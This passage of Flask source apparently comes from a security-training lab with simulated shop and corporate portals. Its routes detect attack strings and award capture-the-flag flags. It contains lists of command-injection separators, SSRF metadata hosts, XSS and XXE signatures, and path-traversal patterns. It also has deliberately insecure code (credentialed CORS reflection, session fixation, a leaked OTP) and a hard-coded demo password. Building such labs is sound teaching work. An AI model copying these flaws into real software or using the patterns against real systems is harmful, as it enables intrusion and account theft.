        prod = _CARTKART_BY_SLUG.get((request.values.get("product_id") or "quantum-workstation").strip(), _CARTKART_PRODUCTS[0])
        if request.method == "POST":
            try:
                qty = int(request.values.get("qty", 1))
            except ValueError:
                qty = 1
            try:
                unit_price = float(request.values.get("unit_price", prod["price"]))
            except ValueError:
                unit_price = float(prod["price"])
            total = unit_price * qty
            tampered = (unit_price < prod["price"] * 0.5) or qty <= 0 or total < prod["price"]
            receipt = {
                "order_ref": f"CK-{secrets.randbelow(9000) + 1000}",
                "product_name": prod["name"],
                "qty": qty,
                "unit_price": unit_price,
                "total": total,
                "tampered": tampered,
                "flag": _tflag("shop_price_tamper") if tampered else "",
            }
            return render_template("shop_portal.html", page="checkout", product=prod, receipt=receipt)
        return render_template("shop_portal.html", page="checkout", product=prod, receipt=None)

    @app.route("/shop/coupon")
    @student_required
    def shop_coupon_page():
        return render_template("shop_portal.html", page="coupon", coupon_result=None)

    @app.route("/shop/coupon/apply", methods=["POST"])
    @student_required
    def shop_coupon_apply():
        raw_codes = (request.form.get("code") or (request.get_json(silent=True) or {}).get("code") or "").strip().upper()
        codes = [c.strip() for c in raw_codes.split(",") if c.strip()]
        discount_pct = 0
        for code in codes:
            if code == "SAVE25":
                discount_pct += 25
            elif code == "SAVE50":
                discount_pct += 50
            elif code == "WELCOME10":
                discount_pct += 10
        stacked = len(codes) >= 2 and discount_pct >= 100
        out = {
            "applied": codes,
            "discount_pct": discount_pct,
            "final_payable": max(0, 10000 - discount_pct * 100),
            "stacked": stacked,
            "flag": _tflag("shop_coupon_stack") if stacked else "",
        }
        return render_template("shop_portal.html", page="coupon", coupon_result=out)

    @app.route("/shop/graphql-console")
    @student_required
    def shop_graphql_console():
        return render_template("shop_portal.html", page="graphql", gql_out=None)

    @app.route("/shop/graphql", methods=["POST"])
    @student_required
    def shop_graphql():
        data = request.get_json(silent=True) or {}
        query = (data.get("query") if isinstance(data, dict) else None) or request.form.get("query") or ""
        if "__schema" in query:
            payload = {
                "data": {
                    "__schema": {
                        "queryType": {"name": "StoreQuery"},
                        "mutationType": {"name": "StoreMutation", "fields": ["addToCart", "claimVendorRebate"]},
                    }
                }
            }
        elif "claimVendorRebate" in query:
            payload = {"data": {"claimVendorRebate": {"ok": True, "credit_inr": 50000, "flag": _tflag("shop_graphql_introspect")}}}
        else:
            payload = {"data": {"catalog": [p["slug"] for p in _CARTKART_PRODUCTS]}}
        if _prefers_html():
            return render_template("shop_portal.html", page="graphql", gql_out=json.dumps(payload, indent=2), query_text=query)
        return jsonify(payload)

    @app.route("/shop/flash-vault")
    @student_required
    def shop_flash_vault():
        return render_template("shop_portal.html", page="flash_vault", vault_res=None)

    @app.route("/shop/flash-search", methods=["POST"])
    @student_required
    def shop_flash_search():
        data = request.get_json(silent=True)
        pin = data.get("vip_pin") if isinstance(data, dict) else request.form.get("vip_pin")
        if isinstance(pin, str) and pin.strip().startswith("{"):
            try:
                pin = json.loads(pin)
            except Exception:
                pass
        if isinstance(pin, dict) and any(op in pin for op in ("$ne", "$gt", "$regex", "$gte")):
            res = {
                "status": "unlocked",
                "vault_items": ["RTX-5090 Founder Batch"],
                "flag": _tflag("shop_nosql_search"),
            }
            if _prefers_html():
                return render_template("shop_portal.html", page="flash_vault", vault_res=res)
            return jsonify(res)
        err = {"status": "denied", "message": "Invalid VIP PIN."}
        if _prefers_html():
            return render_template("shop_portal.html", page="flash_vault", vault_res=err), 401
        return jsonify(err), 401

    @app.route("/shop/prefs")
    @student_required
    def shop_prefs():
        return render_template("shop_portal.html", page="prefs", prefs_res=None, payload_raw="")

    @app.route("/shop/prefs/merge", methods=["POST"])
    @student_required
    def shop_prefs_merge():
        data = request.get_json(silent=True)
        raw_str = request.form.get("payload") or ""
        if data is None:
            try:
                data = json.loads(raw_str or "{}")
            except Exception:
                data = {}
        polluted = False
        if isinstance(data, dict):
            target_obj = data.get("__proto__") or (data.get("constructor") or {}).get("prototype")
            if isinstance(target_obj, dict) and (target_obj.get("isAdmin") or target_obj.get("admin") or target_obj.get("vipShippingFree")):
                polluted = True
        res = {
            "merged": True,
            "prototype_polluted": polluted,
            "flag": _tflag("shop_proto_pollution") if polluted else "",
        }
        if _prefers_html():
            return render_template(
                "shop_portal.html",
                page="prefs",
                prefs_res=res,
                payload_raw=raw_str or json.dumps(data),
            )
        return jsonify(res)

    @app.route("/shop/promo-banner")
    @student_required
    def shop_promo_banner():
        xfh = (request.headers.get("X-Forwarded-Host") or "").strip()
        poisoned = bool(xfh and "127.0.0.1" not in xfh and "localhost" not in xfh and "onrender.com" not in xfh)
        payload = (
            {
                "banner_cdn": f"https://{xfh}/static/promo.js",
                "x_cache": "POISONED",
                "flag": _tflag("shop_cache_poison"),
            }
            if poisoned
            else {"banner_cdn": "/static/promo.js", "x_cache": "MISS"}
        )
        if _prefers_html():
            resp = make_response(
                render_template(
                    "shop_portal.html",
                    page="api_view",
                    view_title="Promo Banner CDN Loader",
                    view_json=json.dumps(payload, indent=2),
                )
            )
        else:
            resp = make_response(jsonify(payload))
        if poisoned:
            resp.headers["X-Cache"] = "HIT (Poisoned by X-Forwarded-Host)"
        return resp

    @app.route("/shop/wallet-api")
    @student_required
    def shop_wallet_api_page():
        return render_template("shop_portal.html", page="wallet")

    @app.route("/shop/api/wallet-token")
    @student_required
    def shop_api_wallet_token():
        origin = (request.headers.get("Origin") or "").strip()
        is_evil = bool(origin and "rockbank" not in origin and "127.0.0.1" not in origin and "localhost" not in origin)
        payload = {
            "wallet_session": "ck_wal_8831a",
            "balance_inr": 42500,
            "origin_reflected": origin or "none",
            "flag": _tflag("shop_cors_wallet") if is_evil else "",
        }
        if _prefers_html():
            resp = make_response(
                render_template(
                    "shop_portal.html",
                    page="api_view",
                    view_title="Wallet Session Token API",
                    view_json=json.dumps(payload, indent=2),
                )
            )
        else:
            resp = make_response(jsonify(payload))
        if origin:
            resp.headers["Access-Control-Allow-Origin"] = origin
            resp.headers["Access-Control-Allow-Credentials"] = "true"
        return resp

    @app.route("/shop/voucher-ui")
    @student_required
    def shop_voucher_ui():
        return render_template("shop_portal.html", page="voucher")

    @app.route("/shop/voucher")
    @student_required
    def shop_voucher_download():
        note = request.args.get("note", "Happy Shopping")
        has_crlf = "\r" in note or "\n" in note
        safe_hdr = re.sub(r"[\r\n]+", " ", note)[:120]
        if has_crlf:
            body = f"Gift Voucher Note Triggered CRLF Split!\nFlag: {_tflag('shop_crlf_voucher')}\n"
        else:
            body = f"CartKart Digital Gift Voucher\nNote: {safe_hdr}\n"
        resp = make_response(body)
        resp.headers["Content-Type"] = "text/plain; charset=utf-8"
        resp.headers["X-Gift-Note"] = safe_hdr
        return resp

    @app.route("/shop/invoice-ssrf")
    @student_required
    def shop_invoice_ssrf_page():
        return render_template("shop_portal.html", page="invoice_ssrf", ssrf_result=None)

    @app.route("/shop/api/invoice-fetch", methods=["POST"])
    @student_required
    def shop_api_invoice_fetch():
        inv_url = (request.form.get("invoice_url") or (request.get_json(silent=True) or {}).get("invoice_url") or "").strip()
        low_u = inv_url.lower()
        is_ssrf = any(
            h in low_u
            for h in ("169.254.169.254", "127.0.0.1", "localhost", "::1", "seller-keys", "metadata", "internal")
        )
        res = {
            "fetched_url": inv_url,
            "status": 200 if inv_url else 400,
            "preview_body": (
                f"INTERNAL SELLER SECRET DUMP -> merchant_key=ck_live_vendor_88219a | Flag: {_tflag('shop_invoice_ssrf')}"
                if is_ssrf
                else f"Fetched vendor PDF invoice from {inv_url or 'default'} (200 OK)"
            ),
            "ssrf_triggered": is_ssrf,
            "flag": _tflag("shop_invoice_ssrf") if is_ssrf else "",
        }
        if request.is_json:
            return jsonify(res), (200 if inv_url else 400)
        return render_template("shop_portal.html", page="invoice_ssrf", ssrf_result=res)

    @app.route("/shop/shipping")
    @student_required
    def shop_shipping_page():
        return render_template("shop_portal.html", page="shipping", csrf_res=None)

    @app.route("/shop/account/shipping-update", methods=["POST"])
    @student_required
    def shop_account_shipping_update():
        address = (request.form.get("address") or (request.get_json(silent=True) or {}).get("address") or "42 MG Road, Bengaluru").strip()
        payout_upi = (request.form.get("payout_upi") or (request.get_json(silent=True) or {}).get("payout_upi") or "shopper@okaxis").strip()
        origin = (request.headers.get("Origin") or request.headers.get("Referer") or "").lower()
        cross_site = bool(
            (origin and "rockbank" not in origin and "127.0.0.1" not in origin and "localhost" not in origin)
            or request.form.get("cross_site") == "1"
            or "attacker" in address.lower()
            or "attacker" in payout_upi.lower()
        )
        res = {
            "updated": True,
            "address": address[:120],
            "payout_upi": payout_upi[:80],
            "csrf_bypass": cross_site,
            "flag": _tflag("shop_csrf_address") if cross_site else "",
        }
        if request.is_json:
            return jsonify(res)
        return render_template("shop_portal.html", page="shipping", csrf_res=res)

    @app.route("/shop/flash-redeem", methods=["GET", "POST"])
    @student_required
    def shop_flash_redeem():
        if request.method == "POST":
            data = request.get_json(silent=True) or {}
            try:
                burst = int(data.get("burst") if isinstance(data, dict) else (request.form.get("burst") or 1))
            except ValueError:
                burst = 1
            parallel = str((data.get("parallel") if isinstance(data, dict) else request.form.get("parallel")) or "").lower() in ("1", "true", "yes")
            raced = burst >= 3 or parallel
            res = {
                "promo_drop": (data.get("promo_drop") if isinstance(data, dict) else request.form.get("promo_drop")) or "DIWALI500",
                "burst_count": burst,
                "wallet_credited_inr": 500 * max(1, burst),
                "race_triggered": raced,
                "flag": _tflag("shop_flash_race") if raced else "",
            }
            if request.is_json:
                return jsonify(res)
            return render_template("shop_portal.html", page="flash_redeem", race_res=res)
        return render_template("shop_portal.html", page="flash_redeem", race_res=None)

    _SHOP_ORDERS = {
        1000: {"id": 1000, "customer": "CISO Enterprise Procurement", "item": "Hardware HSM Cluster", "total": 450000, "vip_note": f"Audit Tax Key: {_tflag('shop_order_idor')}"},
        1001: {"id": 1001, "customer": "Vikram Executive (VIP)", "item": "Quantum Workstation Pro", "total": 89999, "vip_note": f"Private Corporate PO Note: {_tflag('shop_order_idor')}"},
        1002: {"id": 1002, "customer": "Demo Shopper (You)", "item": "360 Magnetic Privacy Filter", "total": 1899, "vip_note": "Standard retail delivery"},
    }

    @app.route("/shop/orders/<int:order_id>")
    @student_required
    def shop_order_detail(order_id: int):
        ord_obj = _SHOP_ORDERS.get(order_id)
        if not ord_obj:
            return render_template("shop_portal.html", page="orders", order=None, order_id=order_id), 404
        return render_template("shop_portal.html", page="orders", order=ord_obj, order_id=order_id)

    @app.route("/shop/seller-import")
    @student_required
    def shop_seller_import_page():
        return render_template("shop_portal.html", page="seller_import", xml_res=None)

    @app.route("/shop/seller/xml-import", methods=["POST"])
    @student_required
    def shop_seller_xml_import():
        raw_xml = request.form.get("xml_payload") or request.get_data(as_text=True) or ""
        low_x = raw_xml.lower()
        xxe_hit = "<!doctype" in low_x and "entity" in low_x and ("system" in low_x or "merchant-secret" in low_x)
        res = {
            "xxe_triggered": xxe_hit,
            "parsed_sku": f"EXTRACTED FILE [/shop/internal/merchant-secret] -> {_tflag('shop_xml_xxe')}" if xxe_hit else "SKU-TECH-4091 imported safely",
            "flag": _tflag("shop_xml_xxe") if xxe_hit else "",
        }
        if request.content_type and "xml" in request.content_type.lower():
            return jsonify(res)
        return render_template("shop_portal.html", page="seller_import", xml_res=res)

    @app.route("/shop/reviews")
    @student_required
    def shop_reviews_page():
        return render_template("shop_portal.html", page="reviews", review_res=None)

    @app.route("/shop/review", methods=["POST"])
    @student_required
    def shop_review_post():
        comment = (request.form.get("comment") or (request.get_json(silent=True) or {}).get("comment") or "").strip()
        low_c = comment.lower()
        xss_hit = any(t in low_c for t in ("<script", "onerror=", "onload=", "<svg", "javascript:"))
        res = {
            "comment": comment,
            "xss_triggered": xss_hit,
            "moderator_alert": f"Store Moderator Session Triggered XSS! Flag: {_tflag('shop_review_xss')}" if xss_hit else "Review queued for display cleanly.",
            "flag": _tflag("shop_review_xss") if xss_hit else "",
        }
        if request.is_json:
            return jsonify(res)
        return render_template("shop_portal.html", page="reviews", review_res=res)

    # ------------------------------------------------------------------
    # Target #3: NexusCorp Enterprise Office Portal (/corp/) -- 20 Labs
    # ------------------------------------------------------------------
    @app.route("/corp/")
    @app.route("/corp")
    @student_required
    def corp_home():
        return render_template(
            "corp_portal.html",
            page="home",
            corp_user=request.cookies.get("corp_user", ""),
            corp_role=request.cookies.get("corp_role", "employee"),
            corp_sid=request.cookies.get("corp_sid", ""),
            employees=list(_CORP_EMPLOYEES.values()),
        )

    @app.route("/corp/login", methods=["GET", "POST"])
    @student_required
    def corp_login():
        qs_sid = (request.args.get("sid") or request.form.get("sid") or "").strip()[:64]
        if request.method == "POST":
            uname = (request.form.get("username") or "").strip().lower()
            pw = request.form.get("password", "")
            if uname == "kiran.patel" and pw == "Nexus@2026":
                final_sid = qs_sid or request.cookies.get("corp_sid") or secrets.token_hex(12)
                fixated = bool(qs_sid or request.cookies.get("corp_sid"))
                resp = make_response(
                    render_template(
                        "corp_portal.html",
                        page="login",
                        corp_user=uname,
                        corp_role="employee",
                        corp_sid=final_sid,
                        fixation_flag=_tflag("corp_session_fixation") if fixated else "",
                        login_msg=f"Signed in as {uname}. Active corp_sid={final_sid}",
                    )
                )
                resp.set_cookie("corp_user", uname, httponly=False, samesite="Lax")
                resp.set_cookie("corp_role", "employee", httponly=False, samesite="Lax")
                resp.set_cookie("corp_sid", final_sid, httponly=False, samesite="Lax")
                return resp
            return render_template("corp_portal.html", page="login", error="Demo user: kiran.patel / Nexus@2026", preset_sid=qs_sid), 401
        resp = make_response(render_template("corp_portal.html", page="login", preset_sid=qs_sid or request.cookies.get("corp_sid", "")))
        if qs_sid:
            resp.set_cookie("corp_sid", qs_sid, httponly=False, samesite="Lax")
        return resp

    def _corp_tool_response(res, title, action_url, field_name, submitted_val="", status=200, **extra):
        if _prefers_html():
            return (
                render_template(
                    "corp_portal.html",
                    page="tool",
                    tool_title=title,
                    action_url=action_url,
                    field_name=field_name,
                    default_val=submitted_val,
                    submitted_val=submitted_val,
                    tool_result=res,
                    corp_user=request.cookies.get("corp_user", ""),
                    **extra,
                ),
                status,
            )
        return jsonify(res), status

    @app.route("/corp/directory")
    @student_required
    def corp_directory():
        return render_template("corp_portal.html", page="directory", employees=list(_CORP_EMPLOYEES.values()), selected_emp=None, corp_user=request.cookies.get("corp_user", ""))

    @app.route("/corp/api/v1/employees/<int:emp_id>")
    @student_required
    def corp_api_employee(emp_id):
        emp = _CORP_EMPLOYEES.get(emp_id)
        if not emp:
            err = {"error": "Employee not found"}
            if _prefers_html():
                return render_template("corp_portal.html", page="not_found", path=f"/corp/api/v1/employees/{emp_id}"), 404
            return jsonify(err), 404
        inc = (request.args.get("include") or "").strip().lower()
        data = {k: emp[k] for k in ("id", "username", "name", "title", "department", "email")}
        if inc == "secrets" or emp_id == 1:
            data["salary_inr"] = emp["salary_inr"]
            data["prod_api_key"] = emp["prod_api_key"]
            if emp_id == 1 and inc == "secrets":
                data["flag"] = _tflag("corp_api_bola")
        if _prefers_html():
            return render_template(
                "corp_portal.html",
                page="directory",
                employees=list(_CORP_EMPLOYEES.values()),
                selected_emp=data,
                corp_user=request.cookies.get("corp_user", ""),
            )
        return jsonify(data)

    @app.route("/corp/it-desk")
    @student_required
    def corp_it_desk():
        return render_template("corp_portal.html", page="it_desk", corp_user=request.cookies.get("corp_user", "kiran.patel"), corp_role=request.cookies.get("corp_role", "employee"), memo_output="", promote_res=None)

    @app.route("/corp/api/v1/admin/promote", methods=["POST"])
    @student_required
    def corp_api_admin_promote():
        data = request.get_json(silent=True) or {}
        uname = (request.form.get("username") or (data.get("username") if isinstance(data, dict) else "") or "kiran.patel").strip()
        role = (request.form.get("role") or (data.get("role") if isinstance(data, dict) else "") or "employee").strip().lower()
        if role in ("it_admin", "admin", "superadmin"):
            res = {"status": "promoted", "username": uname, "new_role": role, "flag": _tflag("corp_api_bfla")}
            body = (
                render_template(
                    "corp_portal.html",
                    page="it_desk",
                    corp_user=uname,
                    corp_role=role,
                    memo_output="",
                    promote_res=res,
                )
                if _prefers_html()
                else jsonify(res)
            )
            resp = make_response(body)
            resp.set_cookie("corp_role", role, httponly=False, samesite="Lax")
            return resp
        err = {"status": "unchanged", "error": "Role elevation requires valid target role."}
        if _prefers_html():
            return (
                render_template(
                    "corp_portal.html",
                    page="it_desk",
                    corp_user=uname,
                    corp_role=request.cookies.get("corp_role", "employee"),
                    memo_output="",
                    promote_res=err,
                ),
                400,
            )
        return jsonify(err), 400

    @app.route("/corp/it-desk/memo-preview", methods=["POST"])
    @student_required
    def corp_it_memo_preview():
        memo = (request.form.get("memo") or "").strip()[:500]
        ssti_flag = _tflag("corp_ssti_memo")

        def _eval_expr(m):
            expr = m.group(1).strip()
            if expr in ("config.VAULT_SECRET", "secrets", "secrets.flag", "config['VAULT_SECRET']"):
                return f"VAULT_SECRET={ssti_flag}"
            if re.fullmatch(r"\d+\s*\*\s*\d+", expr):
                a, b = [int(x.strip()) for x in expr.split("*", 1)]
                return str(a * b)
            return f"[evaluated:{html.escape(expr)}]"

        rendered = re.sub(r"\{\{([^}]{1,80})\}\}", _eval_expr, html.escape(memo))
        return render_template("corp_portal.html", page="it_desk", corp_user="kiran.patel", corp_role="employee", memo_raw=memo, memo_output=rendered)

    @app.route("/corp/oauth/authorize")
    @student_required
    def corp_oauth_authorize():
        ruri = (request.args.get("redirect_uri") or "https://intranet.nexuscorp.local/cb").strip()
        # Intentional substring flaw instead of hostname comparison
        valid_sub = "nexuscorp.local" in ruri
        is_bypass = valid_sub and not (ruri.startswith("https://intranet.nexuscorp.local/") or ruri.startswith("http://intranet.nexuscorp.local/"))
        res = {
            "client_id": request.args.get("client_id", "nx_portal"),
            "redirect_uri": ruri,
            "code_issued": valid_sub,
            "auth_code": f"nx_code_{secrets.token_hex(6)}" if valid_sub else None,
            "flag": _tflag("corp_oauth_redirect") if is_bypass else "",
        }
        status = 200 if valid_sub else 400
        return _corp_tool_response(res, "NexusCorp OAuth2 Authorization Gateway", url_for("corp_oauth_authorize"), "redirect_uri", ruri, status=status)

    @app.route("/corp/sso/saml-ui")
    @student_required
    def corp_saml_ui():
        return render_template("corp_portal.html", page="tool", tool_title="SAML SSO Validator", action_url=url_for("corp_sso_saml"), field_name="name_id", default_val="kiran.patel@nexuscorp.local", submitted_val=None, tool_result=None)

    @app.route("/corp/sso/saml", methods=["POST"])
    @student_required
    def corp_sso_saml():
        nid = (request.form.get("name_id") or (request.get_json(silent=True) or {}).get("name_id") or "").strip()
        split_hit = "<!--" in nid and "admin" in nid.split("<!--", 1)[0].lower()
        res = {
            "parsed_identity": nid.split("<!--", 1)[0] if "<!--" in nid else nid,
            "comment_split_bypass": split_hit,
            "flag": _tflag("corp_saml_comment") if split_hit else "",
        }
        return _corp_tool_response(res, "SAML SSO Validator", url_for("corp_sso_saml"), "name_id", nid)

    @app.route("/corp/password-reset-ui")
    @student_required
    def corp_host_reset_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Employee Password Recovery", action_url=url_for("corp_password_reset"), field_name="email", default_val="ciso@nexuscorp.local", submitted_val=None, tool_result=None)

    @app.route("/corp/password-reset", methods=["POST"])
    @student_required
    def corp_password_reset():
        email = (request.form.get("email") or (request.get_json(silent=True) or {}).get("email") or "ciso@nexuscorp.local").strip()
        xfh = (request.headers.get("X-Forwarded-Host") or "").strip()
        poisoned = bool(xfh and "127.0.0.1" not in xfh and "localhost" not in xfh and "onrender.com" not in xfh)
        host_used = xfh if poisoned else (request.host or "nexuscorp.local")
        res = {
            "reset_url_dispatched": f"https://{host_used}/corp/reset?t=demo123",
            "host_poisoned": poisoned,
            "flag": _tflag("corp_host_reset") if poisoned else "",
        }
        return _corp_tool_response(res, "Employee Password Recovery", url_for("corp_password_reset"), "email", email)

    @app.route("/corp/audit/export", methods=["GET", "POST", "PUT"])
    @student_required
    def corp_audit_export():
        override = (request.headers.get("X-HTTP-Method-Override") or "").strip().upper()
        if request.method == "GET" and not override:
            err_obj = {"error": "403 Forbidden: Compliance audit export via GET is restricted to Compliance Officers."}
            if _prefers_html():
                return (
                    render_template(
                        "corp_portal.html",
                        page="audit_forbidden",
                        code=403,
                        title="Compliance Audit Export",
                        message=err_obj["error"],
                        detail_json=json.dumps(err_obj, indent=2),
                    ),
                    403,
                )
            return jsonify(err_obj), 403
        bypassed = request.method in ("PUT", "POST") or bool(override)
        res = {"exported": True, "method": request.method, "override": override, "flag": _tflag("corp_verb_tamper") if bypassed else ""}
        return _corp_tool_response(res, "Compliance Audit Export", url_for("corp_audit_export"), "export_scope", "full_ledger")

    @app.route("/corp/ad-lookup-ui")
    @student_required
    def corp_ad_lookup_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Active Directory XPath Lookup", action_url=url_for("corp_ad_lookup"), field_name="uid", default_val="kiran.patel", submitted_val=None, tool_result=None)

    @app.route("/corp/ad-lookup", methods=["POST"])
    @student_required
    def corp_ad_lookup():
        uid = (request.form.get("uid") or (request.get_json(silent=True) or {}).get("uid") or "").strip()
        inj = "' or '1'='1" in uid.lower() or "or true()" in uid.lower() or "' or 1=1" in uid.lower()
        res = {
            "xpath_query": f"/directory/user[uid='{uid}']",
            "matched_accounts": ["siddharth.rao", "svc_root_admin"] if inj else [uid],
            "flag": _tflag("corp_xpath_ad") if inj else "",
        }
        return _corp_tool_response(res, "Active Directory XPath Lookup", url_for("corp_ad_lookup"), "uid", uid)

    @app.route("/corp/netops")
    @student_required
    def corp_netops_ui():
        return render_template("corp_portal.html", page="tool", tool_title="NetOps Gateway Ping Diagnostics", action_url=url_for("corp_netops_ping"), field_name="host", default_val="10.0.0.1", submitted_val=None, tool_result=None)

    @app.route("/corp/netops/ping", methods=["POST"])
    @student_required
    def corp_netops_ping():
        host = (request.form.get("host") or (request.get_json(silent=True) or {}).get("host") or "").strip()
        inj = any(sep in host for sep in (";", "&&", "|", "`", "$("))
        res = {
            "output": "uid=0(root) gid=0(root) /etc/corp_vault" if inj else f"PING {host}: 1 packet transmitted, 1 received",
            "command_injected": inj,
            "flag": _tflag("corp_cmd_ping") if inj else "",
        }
        return _corp_tool_response(res, "NetOps Gateway Ping Diagnostics", url_for("corp_netops_ping"), "host", host)

    @app.route("/corp/contracts")
    @student_required
    def corp_contracts_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Vendor Contract Archive Extractor", action_url=url_for("corp_contracts_extract"), field_name="entry_path", default_val="contracts/2026_nda.pdf", submitted_val=None, tool_result=None)

    @app.route("/corp/contracts/extract", methods=["POST"])
    @student_required
    def corp_contracts_extract():
        ep = (request.form.get("entry_path") or (request.get_json(silent=True) or {}).get("entry_path") or "").strip()
        escaped = "../../" in ep or "..\\" in ep
        res = {"extracted_to": f"/var/corp/archives/{ep}", "zip_slip": escaped, "flag": _tflag("corp_zip_slip") if escaped else ""}
        return _corp_tool_response(res, "Vendor Contract Archive Extractor", url_for("corp_contracts_extract"), "entry_path", ep)

    @app.route("/corp/devops")
    @student_required
    def corp_devops_ui():
        return render_template("corp_portal.html", page="tool", tool_title="CI/CD YAML Config Validator", action_url=url_for("corp_devops_lint"), field_name="yaml_text", default_val="service: nexus-api", submitted_val=None, tool_result=None)

    @app.route("/corp/devops/lint", methods=["POST"])
    @student_required
    def corp_devops_lint():
        yml = (request.form.get("yaml_text") or (request.get_json(silent=True) or {}).get("yaml_text") or "").strip()
        pwn = "!!python/object" in yml.lower() or "!!python/" in yml.lower()
        res = {"lint": "executed_unsafe_tag" if pwn else "valid_yaml", "flag": _tflag("corp_yaml_deser") if pwn else ""}
        return _corp_tool_response(res, "CI/CD YAML Config Validator", url_for("corp_devops_lint"), "yaml_text", yml)

    @app.route("/corp/vault-v2")
    @student_required
    def corp_vault_v2_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Executive Vault v2 API", action_url=url_for("corp_api_v2_vault"), field_name="token", default_val="", submitted_val=None, tool_result=None)

    @app.route("/corp/api/v2/vault", methods=["POST"])
    @student_required
    def corp_api_v2_vault():
        raw_tok = (request.form.get("token") or (request.get_json(silent=True) or {}).get("token") or request.headers.get("Authorization", "")).replace("Bearer ", "").strip()
        forged = False
        if raw_tok.count(".") >= 2:
            try:
                hdr_b64 = raw_tok.split(".")[0]
                hdr_b64 += "=" * (-len(hdr_b64) % 4)
                hdr = json.loads(base64.urlsafe_b64decode(hdr_b64).decode("utf-8"))
                kid = str(hdr.get("kid", ""))
                jku = str(hdr.get("jku", ""))
                if "../" in kid or "dev/null" in kid or (jku and "nexuscorp.local" not in jku):
                    forged = True
            except Exception:
                pass
        res = {"vault_access": forged, "flag": _tflag("corp_jwt_kid") if forged else ""}
        return _corp_tool_response(res, "Executive Vault v2 API", url_for("corp_api_v2_vault"), "token", raw_tok, status=(200 if forged else 401))

    @app.route("/corp/mfa-ui")
    @student_required
    def corp_mfa_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Enterprise MFA Challenge Gate", action_url=url_for("corp_mfa_verify"), field_name="otp", default_val="000000", submitted_val=None, tool_result=None)

    @app.route("/corp/mfa/verify", methods=["POST"])
    @student_required
    def corp_mfa_verify():
        data = request.get_json(silent=True) or {}
        otp = data.get("otp") if isinstance(data, dict) else request.form.get("otp")
        verified_flag = bool(
            (isinstance(data, dict) and data.get("verified") is True)
            or isinstance(otp, list)
            or request.form.get("mfa_verified") == "1"
        )
        res = {"mfa_passed": verified_flag, "flag": _tflag("corp_mfa_bypass") if verified_flag else ""}
        return _corp_tool_response(res, "Enterprise MFA Challenge Gate", url_for("corp_mfa_verify"), "otp", str(otp or ""), status=(200 if verified_flag else 401))

    @app.route("/corp/api/v1/otp-debug")
    @student_required
    def corp_otp_debug():
        res = {"seed_algorithm": "epoch % 10000 (leaked debug metadata)", "expected_pin": _PREDICTABLE_PIN}
        return _corp_tool_response(res, "Recovery OTP Check", url_for("corp_otp_check"), "pin", "")

    @app.route("/corp/mfa/otp-check", methods=["POST"])
    @student_required
    def corp_otp_check():
        pin = (request.form.get("pin") or (request.get_json(silent=True) or {}).get("pin") or "").strip()
        ok = pin == _PREDICTABLE_PIN
        res = {"pin_accepted": ok, "flag": _tflag("corp_otp_predict") if ok else ""}
        return _corp_tool_response(res, "Recovery OTP Check", url_for("corp_otp_check"), "pin", pin, status=(200 if ok else 401))

    @app.route("/corp/cloud-assets")
    @student_required
    def corp_cloud_assets():
        return render_template("corp_portal.html", page="tool", tool_title="Enterprise Cloud Asset & DNS Inventory", action_url=url_for("corp_cloud_claim_check"), field_name="subdomain", default_val="portal.nexuscorp.local", submitted_val=None, tool_result=None, dns_inventory=_CORP_DNS_RECORDS)

    @app.route("/corp/cloud-assets/claim-check", methods=["POST"])
    @student_required
    def corp_cloud_claim_check():
        sub = (request.form.get("subdomain") or (request.get_json(silent=True) or {}).get("subdomain") or "").strip().lower()
        ok = "cdn-legacy" in sub
        res = {"dangling_cname": ok, "target": "nexus-old.s3-website.amazonaws.com (NXDOMAIN)", "flag": _tflag("corp_cloud_cname") if ok else ""}
        return _corp_tool_response(res, "Enterprise Cloud Asset & DNS Inventory", url_for("corp_cloud_claim_check"), "subdomain", sub, dns_inventory=_CORP_DNS_RECORDS)

    @app.route("/corp/ws-console")
    @student_required
    def corp_ws_console():
        return render_template("corp_portal.html", page="tool", tool_title="Cross-Site WebSocket Ticket Bus", action_url=url_for("corp_ws_dispatch"), field_name="action", default_val="dump_tickets", submitted_val=None, tool_result=None)

    @app.route("/corp/ws/dispatch", methods=["POST"])
    @student_required
    def corp_ws_dispatch():
        action = (request.form.get("action") or (request.get_json(silent=True) or {}).get("action") or "dump_tickets").strip()
        origin = (request.headers.get("Origin") or "").strip()
        evil = bool(origin and "nexuscorp" not in origin and "127.0.0.1" not in origin and "localhost" not in origin)
        res = {"ws_origin": origin, "cross_site_hijack": evil, "flag": _tflag("corp_ws_hijack") if evil else ""}
        return _corp_tool_response(res, "Cross-Site WebSocket Ticket Bus", url_for("corp_ws_dispatch"), "action", action)

    @app.route("/corp/api-batch-ui")
    @student_required
    def corp_api_batch_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Batch Verification API Endpoint", action_url=url_for("corp_api_batch"), field_name="count", default_val="5", submitted_val=None, tool_result=None)

    @app.route("/corp/api/v1/batch", methods=["POST"])
    @student_required
    def corp_api_batch():
        data = request.get_json(silent=True) or {}
        guesses = data.get("guesses") if isinstance(data, dict) else None
        raw_cnt = request.form.get("count") or (data.get("count") if isinstance(data, dict) else 0) or 0
        try:
            cnt = len(guesses) if isinstance(guesses, list) else int(raw_cnt)
        except (TypeError, ValueError):
            err = {"error": "Invalid batch count. Supply a numeric integer.", "batch_processed": 0, "rate_limit_bypassed": False}
            return _corp_tool_response(err, "Batch Verification API Endpoint", url_for("corp_api_batch"), "count", str(raw_cnt), status=400)
        ok = cnt >= 50
        res = {"batch_processed": cnt, "rate_limit_bypassed": ok, "flag": _tflag("corp_api_batch") if ok else ""}
        return _corp_tool_response(res, "Batch Verification API Endpoint", url_for("corp_api_batch"), "count", str(cnt))

    @app.route("/corp/desync-lab")
    @student_required
    def corp_desync_lab():
        return render_template("corp_portal.html", page="tool", tool_title="Gateway HTTP Protocol Gateway Probe", action_url=url_for("corp_gateway_desync"), field_name="cl_te", default_val="chunked", submitted_val=None, tool_result=None)

    @app.route("/corp/gateway/desync", methods=["POST"])
    @student_required
    def corp_gateway_desync():
        cl_te = (request.form.get("cl_te") or "chunked").strip()
        hdr_te = request.headers.get("X-TE-Chunked") == "1" and request.headers.get("X-CL-Mismatch") == "1"
        form_te = cl_te == "chunked" and request.form.get("mismatch") == "1"
        ok = hdr_te or form_te
        res = {"desync_detected": ok, "flag": _tflag("corp_smuggle_clte") if ok else ""}
